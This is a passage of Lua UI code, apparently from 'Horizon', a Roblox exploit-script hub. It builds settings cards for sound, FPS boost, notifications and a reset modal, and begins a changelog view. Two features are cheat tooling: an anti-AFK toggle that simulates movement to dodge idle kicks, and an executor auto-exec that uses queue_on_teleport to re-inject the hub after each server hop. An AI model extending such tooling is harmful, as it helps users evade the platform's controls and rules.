		MusicCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		MusicCardTitle.BackgroundTransparency = 1
		MusicCardTitle.Parent = MusicCard

		local MusicToggleSwitch = Instance.new("TextButton")
		MusicToggleSwitch.Text = "" 
		MusicToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		MusicToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		MusicToggleSwitch.BackgroundColor3 = ClientConfig.PlayMusic and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		MusicToggleSwitch.Parent = MusicCard
		Instance.new("UICorner", MusicToggleSwitch).CornerRadius = UDim.new(1, 0)

		local MusicToggleKnob = Instance.new("Frame")
		MusicToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		MusicToggleKnob.Position = ClientConfig.PlayMusic and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		MusicToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		MusicToggleKnob.Parent = MusicToggleSwitch
		Instance.new("UICorner", MusicToggleKnob).CornerRadius = UDim.new(1, 0)
		
		MusicToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.PlayMusic = not ClientConfig.PlayMusic
			SaveCurrentSettings()
			MusicToggleSwitch.BackgroundColor3 = ClientConfig.PlayMusic and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(MusicToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.PlayMusic and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
			UpdateMusicState()
		end)

		local MusicDesc = Instance.new("TextLabel")
		MusicDesc.Text = "Enable or disable the hub's relaxing background music."
		MusicDesc.Size = UDim2.new(1, -80, 0, 60)
		MusicDesc.Position = UDim2.new(0, 14, 0, 84)
		MusicDesc.Font = Enum.Font.GothamSemibold
		MusicDesc.TextSize = 11
		MusicDesc.TextColor3 = activeTheme.MutedText
		MusicDesc.TextWrapped = true
		MusicDesc.TextXAlignment = Enum.TextXAlignment.Left
		MusicDesc.TextYAlignment = Enum.TextYAlignment.Top
		MusicDesc.BackgroundTransparency = 1
		MusicDesc.Parent = MusicCard

		local function makeSoundToggle(title, key, desc)
			local card = Instance.new("Frame")
			card.BackgroundColor3 = activeTheme.Card
			card.BorderSizePixel = 0
			card.Parent = ContentContainer
			Instance.new("UICorner", card).CornerRadius = UDim.new(0, 12)
			AnimateCardEntrance(card)

			local t = Instance.new("TextLabel")
			t.Text = title
			t.Size = UDim2.new(1, -90, 0, 20)
			t.Position = UDim2.new(0, 14, 0, 14)
			t.Font = Enum.Font.GothamBold
			t.TextSize = 10
			t.TextColor3 = activeTheme.MutedText
			t.TextXAlignment = Enum.TextXAlignment.Left
			t.BackgroundTransparency = 1
			t.Parent = card

			local sw = Instance.new("TextButton")
			sw.Text = ""
			sw.Size = UDim2.new(0, 50, 0, 26)
			sw.Position = UDim2.new(1, -64, 0, 38)
			sw.BackgroundColor3 = ClientConfig[key] and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			sw.Parent = card
			Instance.new("UICorner", sw).CornerRadius = UDim.new(1, 0)

			local knob = Instance.new("Frame")
			knob.Size = UDim2.new(0, 22, 0, 22)
			knob.Position = ClientConfig[key] and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			knob.Parent = sw
			Instance.new("UICorner", knob).CornerRadius = UDim.new(1, 0)

			sw.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				ClientConfig[key] = not ClientConfig[key]
				SaveCurrentSettings()
				sw.BackgroundColor3 = ClientConfig[key] and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
				TweenService:Create(knob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
					Position = ClientConfig[key] and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
				}):Play()
				if key == "PlayMusic" then UpdateMusicState() end
			end)

			local d = Instance.new("TextLabel")
			d.Text = desc
			d.Size = UDim2.new(1, -80, 0, 50)
			d.Position = UDim2.new(0, 14, 0, 84)
			d.Font = Enum.Font.GothamSemibold
			d.TextSize = 11
			d.TextColor3 = activeTheme.MutedText
			d.TextWrapped = true
			d.TextXAlignment = Enum.TextXAlignment.Left
			d.TextYAlignment = Enum.TextYAlignment.Top
			d.BackgroundTransparency = 1
			d.Parent = card
		end

		makeSoundToggle("CLICK SOUNDS", "SoundClicks", "UI click sounds when pressing buttons.")
		makeSoundToggle("INTRO SOUND", "SoundIntro", "Plays the intro sound when Horizon opens.")


		local AntiAFKCard = Instance.new("Frame")
		AntiAFKCard.BackgroundColor3 = activeTheme.Card
		AntiAFKCard.BorderSizePixel = 0
		AntiAFKCard.Parent = ContentContainer
		Instance.new("UICorner", AntiAFKCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(AntiAFKCard)

		local AntiAFKCardTitle = Instance.new("TextLabel")
		AntiAFKCardTitle.Text = "ANTI-AFK"
		AntiAFKCardTitle.Size = UDim2.new(1, -28, 0, 20)
		AntiAFKCardTitle.Position = UDim2.new(0, 14, 0, 14)
		AntiAFKCardTitle.Font = Enum.Font.GothamBold
		AntiAFKCardTitle.TextSize = 10
		AntiAFKCardTitle.TextColor3 = activeTheme.MutedText
		AntiAFKCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		AntiAFKCardTitle.BackgroundTransparency = 1
		AntiAFKCardTitle.Parent = AntiAFKCard

		local AntiAFKToggleSwitch = Instance.new("TextButton")
		AntiAFKToggleSwitch.Text = "" 
		AntiAFKToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		AntiAFKToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		AntiAFKToggleSwitch.BackgroundColor3 = ClientConfig.AntiAFK and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		AntiAFKToggleSwitch.Parent = AntiAFKCard
		Instance.new("UICorner", AntiAFKToggleSwitch).CornerRadius = UDim.new(1, 0)

		local AntiAFKToggleKnob = Instance.new("Frame")
		AntiAFKToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		AntiAFKToggleKnob.Position = ClientConfig.AntiAFK and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		AntiAFKToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		AntiAFKToggleKnob.Parent = AntiAFKToggleSwitch
		Instance.new("UICorner", AntiAFKToggleKnob).CornerRadius = UDim.new(1, 0)

		local AntiAFKDesc = Instance.new("TextLabel")
		AntiAFKDesc.Text = "Prevent being kicked for inactivity by simulating movement."
		AntiAFKDesc.Size = UDim2.new(1, -80, 0, 60)
		AntiAFKDesc.Position = UDim2.new(0, 14, 0, 84)
		AntiAFKDesc.Font = Enum.Font.GothamSemibold
		AntiAFKDesc.TextSize = 11
		AntiAFKDesc.TextColor3 = activeTheme.MutedText
		AntiAFKDesc.TextWrapped = true
		AntiAFKDesc.TextXAlignment = Enum.TextXAlignment.Left
		AntiAFKDesc.TextYAlignment = Enum.TextYAlignment.Top
		AntiAFKDesc.BackgroundTransparency = 1
		AntiAFKDesc.Parent = AntiAFKCard

		AntiAFKToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.AntiAFK = not ClientConfig.AntiAFK
			SaveCurrentSettings()
			AntiAFKToggleSwitch.BackgroundColor3 = ClientConfig.AntiAFK and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(AntiAFKToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.AntiAFK and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
		end)

		local FpsBoostCard = Instance.new("Frame")
		FpsBoostCard.BackgroundColor3 = activeTheme.Card
		FpsBoostCard.BorderSizePixel = 0
		FpsBoostCard.Parent = ContentContainer
		Instance.new("UICorner", FpsBoostCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(FpsBoostCard)

		local FpsBoostTitle = Instance.new("TextLabel")
		FpsBoostTitle.Text = "FPS BOOSTER"
		FpsBoostTitle.Size = UDim2.new(1, -90, 0, 20)
		FpsBoostTitle.Position = UDim2.new(0, 14, 0, 14)
		FpsBoostTitle.Font = Enum.Font.GothamBold
		FpsBoostTitle.TextSize = 10
		FpsBoostTitle.TextColor3 = activeTheme.MutedText
		FpsBoostTitle.TextXAlignment = Enum.TextXAlignment.Left
		FpsBoostTitle.BackgroundTransparency = 1
		FpsBoostTitle.Parent = FpsBoostCard

		local FpsToggleSwitch = Instance.new("TextButton")
		FpsToggleSwitch.Text = ""
		FpsToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		FpsToggleSwitch.Position = UDim2.new(1, -64, 0, 12)
		FpsToggleSwitch.BackgroundColor3 = ClientConfig.FpsBoostEnabled and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		FpsToggleSwitch.Parent = FpsBoostCard
		Instance.new("UICorner", FpsToggleSwitch).CornerRadius = UDim.new(1, 0)

		local FpsToggleKnob = Instance.new("Frame")
		FpsToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		FpsToggleKnob.Position = ClientConfig.FpsBoostEnabled and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		FpsToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		FpsToggleKnob.Parent = FpsToggleSwitch
		Instance.new("UICorner", FpsToggleKnob).CornerRadius = UDim.new(1, 0)

		FpsToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.FpsBoostEnabled = not ClientConfig.FpsBoostEnabled
			SaveCurrentSettings()
			FpsToggleSwitch.BackgroundColor3 = ClientConfig.FpsBoostEnabled and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(FpsToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
				Position = ClientConfig.FpsBoostEnabled and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			}):Play()
			ApplyFpsBoost(ClientConfig.FpsBoostLevel)
			SendNotificationToast(ClientConfig.FpsBoostEnabled and "FPS Boost enabled" or "FPS Boost disabled", "info")
		end)

		local FpsLevelLabel = Instance.new("TextLabel")
		FpsLevelLabel.Name = "FpsLevelLabel"
		FpsLevelLabel.Size = UDim2.new(1, -100, 0, 28)
		FpsLevelLabel.Position = UDim2.new(0, 50, 0, 48)
		FpsLevelLabel.Font = Enum.Font.GothamBold
		FpsLevelLabel.TextSize = 14
		FpsLevelLabel.Text = FpsBoostNames[ClientConfig.FpsBoostLevel] or "Low Boost"
		FpsLevelLabel.TextColor3 = activeTheme.Text
		FpsLevelLabel.BackgroundTransparency = 1
		FpsLevelLabel.Parent = FpsBoostCard

		local LeftArrow = Instance.new("TextButton")
		LeftArrow.Size = UDim2.new(0, 32, 0, 32)
		LeftArrow.Position = UDim2.new(0, 14, 0, 46)
		LeftArrow.Text = "◀"
		LeftArrow.Font = Enum.Font.GothamBold
		LeftArrow.TextSize = 16
		LeftArrow.TextColor3 = activeTheme.Text
		LeftArrow.BackgroundColor3 = activeTheme.Background
		LeftArrow.Parent = FpsBoostCard
		Instance.new("UICorner", LeftArrow).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(LeftArrow, {BackgroundColor3 = Color3.fromRGB(40, 42, 40)}, {BackgroundColor3 = activeTheme.Background})

		local RightArrow = Instance.new("TextButton")
		RightArrow.Size = UDim2.new(0, 32, 0, 32)
		RightArrow.Position = UDim2.new(1, -46, 0, 46)
		RightArrow.Text = "▶"
		RightArrow.Font = Enum.Font.GothamBold
		RightArrow.TextSize = 16
		RightArrow.TextColor3 = activeTheme.Text
		RightArrow.BackgroundColor3 = activeTheme.Background
		RightArrow.Parent = FpsBoostCard
		Instance.new("UICorner", RightArrow).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(RightArrow, {BackgroundColor3 = Color3.fromRGB(40, 42, 40)}, {BackgroundColor3 = activeTheme.Background})

		LeftArrow.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			local newLevel = math.max(1, (ClientConfig.FpsBoostLevel or 1) - 1)
			ClientConfig.FpsBoostLevel = newLevel
			FpsLevelLabel.Text = FpsBoostNames[newLevel]
			if ClientConfig.FpsBoostEnabled then
				ApplyFpsBoost(newLevel)
			else
				SaveCurrentSettings()
			end
		end)

		RightArrow.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			local newLevel = math.min(4, (ClientConfig.FpsBoostLevel or 1) + 1)
			ClientConfig.FpsBoostLevel = newLevel
			FpsLevelLabel.Text = FpsBoostNames[newLevel]
			if ClientConfig.FpsBoostEnabled then
				ApplyFpsBoost(newLevel)
			else
				SaveCurrentSettings()
			end
		end)

		local FpsDesc = Instance.new("TextLabel")
		FpsDesc.Text = "Toggle to enable. Use arrows to select boost strength. Higher = more FPS, lower graphics."
		FpsDesc.Size = UDim2.new(1, -28, 0, 50)
		FpsDesc.Position = UDim2.new(0, 14, 0, 90)
		FpsDesc.Font = Enum.Font.GothamSemibold
		FpsDesc.TextSize = 11
		FpsDesc.TextColor3 = activeTheme.MutedText
		FpsDesc.TextWrapped = true
		FpsDesc.TextXAlignment = Enum.TextXAlignment.Left
		FpsDesc.TextYAlignment = Enum.TextYAlignment.Top
		FpsDesc.BackgroundTransparency = 1
		FpsDesc.Parent = FpsBoostCard

		local NotifCard = Instance.new("Frame")
		NotifCard.BackgroundColor3 = activeTheme.Card
		NotifCard.BorderSizePixel = 0
		NotifCard.Parent = ContentContainer
		Instance.new("UICorner", NotifCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(NotifCard)

		local NotifTitle = Instance.new("TextLabel")
		NotifTitle.Text = "NOTIFICATIONS"
		NotifTitle.Size = UDim2.new(1, -90, 0, 20)
		NotifTitle.Position = UDim2.new(0, 14, 0, 14)
		NotifTitle.Font = Enum.Font.GothamBold
		NotifTitle.TextSize = 10
		NotifTitle.TextColor3 = activeTheme.MutedText
		NotifTitle.TextXAlignment = Enum.TextXAlignment.Left
		NotifTitle.BackgroundTransparency = 1
		NotifTitle.Parent = NotifCard

		local NotifToggle = Instance.new("TextButton")
		NotifToggle.Text = ""
		NotifToggle.Size = UDim2.new(0, 50, 0, 26)
		NotifToggle.Position = UDim2.new(1, -64, 0, 38)
		NotifToggle.BackgroundColor3 = ClientConfig.ShowNotifications and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		NotifToggle.Parent = NotifCard
		Instance.new("UICorner", NotifToggle).CornerRadius = UDim.new(1, 0)

		local NotifKnob = Instance.new("Frame")
		NotifKnob.Size = UDim2.new(0, 22, 0, 22)
		NotifKnob.Position = ClientConfig.ShowNotifications and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		NotifKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		NotifKnob.Parent = NotifToggle
		Instance.new("UICorner", NotifKnob).CornerRadius = UDim.new(1, 0)

		NotifToggle.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.ShowNotifications = not ClientConfig.ShowNotifications
			SaveCurrentSettings()
			NotifToggle.BackgroundColor3 = ClientConfig.ShowNotifications and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(NotifKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
				Position = ClientConfig.ShowNotifications and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			}):Play()
			if ClientConfig.ShowNotifications then
				SendNotificationToast("Notifications enabled", "success")
			end
		end)

		local NotifDesc = Instance.new("TextLabel")
		NotifDesc.Text = "Show or hide toast notifications that appear on the right side of the screen."
		NotifDesc.Size = UDim2.new(1, -80, 0, 60)
		NotifDesc.Position = UDim2.new(0, 14, 0, 84)
		NotifDesc.Font = Enum.Font.GothamSemibold
		NotifDesc.TextSize = 11
		NotifDesc.TextColor3 = activeTheme.MutedText
		NotifDesc.TextWrapped = true
		NotifDesc.TextXAlignment = Enum.TextXAlignment.Left
		NotifDesc.TextYAlignment = Enum.TextYAlignment.Top
		NotifDesc.BackgroundTransparency = 1
		NotifDesc.Parent = NotifCard

		local AutoExecCard = Instance.new("Frame")
		AutoExecCard.BackgroundColor3 = activeTheme.Card
		AutoExecCard.BorderSizePixel = 0
		AutoExecCard.Parent = ContentContainer
		Instance.new("UICorner", AutoExecCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(AutoExecCard)

		local AutoExecTitle = Instance.new("TextLabel")
		AutoExecTitle.Text = "CROSS-SERVER AUTO EXEC"
		AutoExecTitle.Size = UDim2.new(1, -90, 0, 20)
		AutoExecTitle.Position = UDim2.new(0, 14, 0, 14)
		AutoExecTitle.Font = Enum.Font.GothamBold
		AutoExecTitle.TextSize = 10
		AutoExecTitle.TextColor3 = activeTheme.MutedText
		AutoExecTitle.TextXAlignment = Enum.TextXAlignment.Left
		AutoExecTitle.BackgroundTransparency = 1
		AutoExecTitle.Parent = AutoExecCard

		local AutoExecToggle = Instance.new("TextButton")
		AutoExecToggle.Text = ""
		AutoExecToggle.Size = UDim2.new(0, 50, 0, 26)
		AutoExecToggle.Position = UDim2.new(1, -64, 0, 38)
		AutoExecToggle.BackgroundColor3 = ClientConfig.CrossServerAutoExec and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		AutoExecToggle.Parent = AutoExecCard
		Instance.new("UICorner", AutoExecToggle).CornerRadius = UDim.new(1, 0)

		local AutoExecKnob = Instance.new("Frame")
		AutoExecKnob.Size = UDim2.new(0, 22, 0, 22)
		AutoExecKnob.Position = ClientConfig.CrossServerAutoExec and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		AutoExecKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		AutoExecKnob.Parent = AutoExecToggle
		Instance.new("UICorner", AutoExecKnob).CornerRadius = UDim.new(1, 0)

		AutoExecToggle.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.CrossServerAutoExec = not ClientConfig.CrossServerAutoExec
			SaveCurrentSettings()
			AutoExecToggle.BackgroundColor3 = ClientConfig.CrossServerAutoExec and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(AutoExecKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
				Position = ClientConfig.CrossServerAutoExec and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			}):Play()
			if ClientConfig.CrossServerAutoExec then
				local hasSrc = PrepareAutoExecFile()
				UpdateCrossServerAutoExec()
				if GetQueueOnTeleport() then
					SendNotificationToast(hasSrc and "Auto-exec ON — no setup needed" or "Auto-exec ON (source missing)", hasSrc and "success" or "warning")
				else
					SendNotificationToast("This executor has no queue_on_teleport", "error")
				end
			else
				SendNotificationToast("Cross-server auto-exec disabled", "info")
			end
		end)

		local AutoExecDesc = Instance.new("TextLabel")
		AutoExecDesc.Text = "When enabled, Horizon re-runs after server hop / teleport automatically. No manual file setup needed."
		AutoExecDesc.Size = UDim2.new(1, -80, 0, 60)
		AutoExecDesc.Position = UDim2.new(0, 14, 0, 84)
		AutoExecDesc.Font = Enum.Font.GothamSemibold
		AutoExecDesc.TextSize = 11
		AutoExecDesc.TextColor3 = activeTheme.MutedText
		AutoExecDesc.TextWrapped = true
		AutoExecDesc.TextXAlignment = Enum.TextXAlignment.Left
		AutoExecDesc.TextYAlignment = Enum.TextYAlignment.Top
		AutoExecDesc.BackgroundTransparency = 1
		AutoExecDesc.Parent = AutoExecCard

		local ResetCard = Instance.new("Frame")
		ResetCard.BackgroundColor3 = activeTheme.Card
		ResetCard.BorderSizePixel = 0
		ResetCard.Parent = ContentContainer
		Instance.new("UICorner", ResetCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ResetCard)

		local ResetTitle = Instance.new("TextLabel")
		ResetTitle.Text = "RESET SETTINGS"
		ResetTitle.Size = UDim2.new(1, -28, 0, 20)
		ResetTitle.Position = UDim2.new(0, 14, 0, 14)
		ResetTitle.Font = Enum.Font.GothamBold
		ResetTitle.TextSize = 10
		ResetTitle.TextColor3 = activeTheme.MutedText
		ResetTitle.TextXAlignment = Enum.TextXAlignment.Left
		ResetTitle.BackgroundTransparency = 1
		ResetTitle.Parent = ResetCard

		local ResetBtn = Instance.new("TextButton")
		ResetBtn.Size = UDim2.new(1, -28, 0, 36)
		ResetBtn.Position = UDim2.new(0, 14, 0, 42)
		ResetBtn.Text = "RESET ALL SETTINGS"
		ResetBtn.Font = Enum.Font.GothamBold
		ResetBtn.TextSize = 12
		ResetBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		ResetBtn.BackgroundColor3 = Color3.fromRGB(192, 57, 43)
		ResetBtn.Parent = ResetCard
		Instance.new("UICorner", ResetBtn).CornerRadius = UDim.new(0, 8)
		ApplyHoverAnimation(ResetBtn, {BackgroundColor3 = Color3.fromRGB(231, 76, 60)}, {BackgroundColor3 = Color3.fromRGB(192, 57, 43)})

		local ResetDesc = Instance.new("TextLabel")
		ResetDesc.Text = "This will restore every setting (theme, keybinds, FPS boost, favorites, etc.) back to default values."
		ResetDesc.Size = UDim2.new(1, -28, 0, 50)
		ResetDesc.Position = UDim2.new(0, 14, 0, 90)
		ResetDesc.Font = Enum.Font.GothamSemibold
		ResetDesc.TextSize = 11
		ResetDesc.TextColor3 = activeTheme.MutedText
		ResetDesc.TextWrapped = true
		ResetDesc.TextXAlignment = Enum.TextXAlignment.Left
		ResetDesc.TextYAlignment = Enum.TextYAlignment.Top
		ResetDesc.BackgroundTransparency = 1
		ResetDesc.Parent = ResetCard

		ResetBtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			local overlay = Instance.new("Frame")
			overlay.Size = UDim2.new(1, 0, 1, 0)
			overlay.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			overlay.BackgroundTransparency = 0.45
			overlay.ZIndex = 80
			overlay.Parent = ScreenGui

			local modal = Instance.new("Frame")
			modal.Size = UDim2.new(0, 340, 0, 180)
			modal.Position = UDim2.new(0.5, 0, 0.5, 0)
			modal.AnchorPoint = Vector2.new(0.5, 0.5)
			modal.BackgroundColor3 = activeTheme.Card
			modal.BorderSizePixel = 0
			modal.ZIndex = 81
			modal.Parent = overlay
			Instance.new("UICorner", modal).CornerRadius = UDim.new(0, 14)

			local title = Instance.new("TextLabel")
			title.Size = UDim2.new(1, -24, 0, 28)
			title.Position = UDim2.new(0, 12, 0, 14)
			title.BackgroundTransparency = 1
			title.Font = Enum.Font.GothamBold
			title.TextSize = 16
			title.TextColor3 = activeTheme.Text
			title.TextXAlignment = Enum.TextXAlignment.Left
			title.Text = "Reset all settings?"
			title.ZIndex = 82
			title.Parent = modal

			local desc = Instance.new("TextLabel")
			desc.Size = UDim2.new(1, -24, 0, 50)
			desc.Position = UDim2.new(0, 12, 0, 48)
			desc.BackgroundTransparency = 1
			desc.Font = Enum.Font.GothamSemibold
			desc.TextSize = 12
			desc.TextColor3 = activeTheme.MutedText
			desc.TextWrapped = true
			desc.TextXAlignment = Enum.TextXAlignment.Left
			desc.Text = "This will reset theme, keybinds, favorites, FPS boost, sounds, and more. Feedback cooldown is kept."
			desc.ZIndex = 82
			desc.Parent = modal

			local cancelBtn = Instance.new("TextButton")
			cancelBtn.Size = UDim2.new(0, 120, 0, 36)
			cancelBtn.Position = UDim2.new(0, 12, 1, -50)
			cancelBtn.Text = "CANCEL"
			cancelBtn.Font = Enum.Font.GothamBold
			cancelBtn.TextSize = 12
			cancelBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			cancelBtn.BackgroundColor3 = Color3.fromRGB(70, 70, 75)
			cancelBtn.ZIndex = 82
			cancelBtn.Parent = modal
			Instance.new("UICorner", cancelBtn).CornerRadius = UDim.new(0, 8)

			local confirmBtn = Instance.new("TextButton")
			confirmBtn.Size = UDim2.new(0, 140, 0, 36)
			confirmBtn.Position = UDim2.new(1, -152, 1, -50)
			confirmBtn.Text = "YES, RESET"
			confirmBtn.Font = Enum.Font.GothamBold
			confirmBtn.TextSize = 12
			confirmBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			confirmBtn.BackgroundColor3 = Color3.fromRGB(200, 50, 50)
			confirmBtn.ZIndex = 82
			confirmBtn.Parent = modal
			Instance.new("UICorner", confirmBtn).CornerRadius = UDim.new(0, 8)

			cancelBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				overlay:Destroy()
			end)

			confirmBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				overlay:Destroy()
				ClientConfig.Theme = "DefaultDark"
				ClientConfig.ToggleKey = "RightShift"
				ClientConfig.UnlockMouseKey = "LeftAlt"
				ClientConfig.ShowStats = true
				ClientConfig.ShowServerControls = true
				ClientConfig.PlayMusic = false
				ClientConfig.SoundClicks = true
				ClientConfig.SoundIntro = true
				ClientConfig.ScriptsExecutedCount = 0
				ClientConfig.Favorites = {}
				ClientConfig.AntiAFK = false
				ClientConfig.FpsBoostEnabled = false
				ClientConfig.FpsBoostLevel = 1
				ClientConfig.ShowNotifications = true
				ClientConfig.CrossServerAutoExec = false
				ClientConfig.UIScale = 0
				CurrentTheme = "DefaultDark"
				SaveCurrentSettings()
				UpdateMusicState()
				ApplyColorThemeScheme()
				StatsFrame.Visible = true
				ServerControlsFrame.Visible = true
				RenderScriptsViewEngine("")
				SendNotificationToast("All settings have been reset!", "success")
			end)
		end)

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, GridLayout.AbsoluteContentSize.Y + 20)
		return
	end

	if CurrentCategory == "Updates" then
		GridLayout.Parent = nil
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local UpdateHistory = {
			{
				Version = "v2.6.0",
				Date = "Jul 2026",
				Changes = {
					"Executor page with multi-tabs, Execute / Clear / Paste / Copy",
					"Server browser with player counts + current server profiles",
					"Console dedupe for repeated errors",
					"Sound pack toggles (clicks / intro / BGM)",
					"Mobile UI autoscale + changelog popup"
				}
			},
			{
				Version = "v2.5.0",
				Date = "July 2026",
				Changes = {
					{Type = "ADDED", Items = {"6 New Scripts", "Mobile Support", "A-Z/Z-A Sorting", "Toggle Switch UI", "Anti-AFK System"}},
					{Type = "FIXED", Items = {"Crashes and lag issues", "Theme switching bugs", "Toggle button responsiveness"}},
					{Type = "REMOVED", Items = {"Nothing"}}
				}
			},
			{
				Version = "v2.4.0",
				Date = "June 2026",
				Changes = {
					{Type = "ADDED", Items = {"Favorites System", "Key System Detection", "Script Categories"}},
					{Type = "FIXED", Items = {"Memory leaks", "UI positioning issues"}},
					{Type = "REMOVED", Items = {"Old deprecated scripts"}}
				}
			},
			{
				Version = "v2.3.0",
				Date = "May 2026",
				Changes = {
					{Type = "ADDED", Items = {"Custom Nametag", "Background Music", "Performance Stats"}},
					{Type = "FIXED", Items = {"Executor compatibility", "Teleport issues"}},
					{Type = "REMOVED", Items = {"Nothing"}}
				}
			},
			{
				Version = "v2.2.0",
				Date = "April 2026",
				Changes = {
					{Type = "ADDED", Items = {"Server Hop", "Rejoin Button", "Auto-exec on teleport"}},
					{Type = "FIXED", Items = {"Console logging", "Clipboard operations"}},
					{Type = "REMOVED", Items = {"Debug prints"}}
				}
			},
			{
				Version = "v2.1.0",
				Date = "March 2026",
				Changes = {
					{Type = "ADDED", Items = {"Theme System", "Multiple Themes", "Keybind System"}},
					{Type = "FIXED", Items = {"UI responsiveness", "Loading times"}},
					{Type = "REMOVED", Items = {"Legacy code"}}
				}
			},
			{
				Version = "v2.0.0",
				Date = "February 2026",
				Changes = {
					{Type = "ADDED", Items = {"Complete UI Redesign", "Modern Card Layout", "Smooth Animations"}},
					{Type = "FIXED", Items = {"All major bugs from v1.x"}},
					{Type = "REMOVED", Items = {"Old UI system"}}
				}
			}
		}

		local SelectedVersionIndex = 1

		local HeaderFrame = Instance.new("Frame")
		HeaderFrame.Name = "UpdatesHeader"
		HeaderFrame.Size = UDim2.new(1, 0, 0, 45)
		HeaderFrame.BackgroundTransparency = 1
		HeaderFrame.Parent = ContentContainer

		local TitleAndDate = Instance.new("TextLabel")
		TitleAndDate.Name = "TitleAndDate"
		TitleAndDate.Size = UDim2.new(0, 300, 1, 0)
		TitleAndDate.Position = UDim2.new(0.5, -150, 0, 0)
		TitleAndDate.BackgroundTransparency = 1
		TitleAndDate.Text = "UPDATE LOGS • " .. UpdateHistory[SelectedVersionIndex].Date
		TitleAndDate.TextColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
		TitleAndDate.Font = Enum.Font.GothamBold
		TitleAndDate.TextSize = 18
		TitleAndDate.TextXAlignment = Enum.TextXAlignment.Center
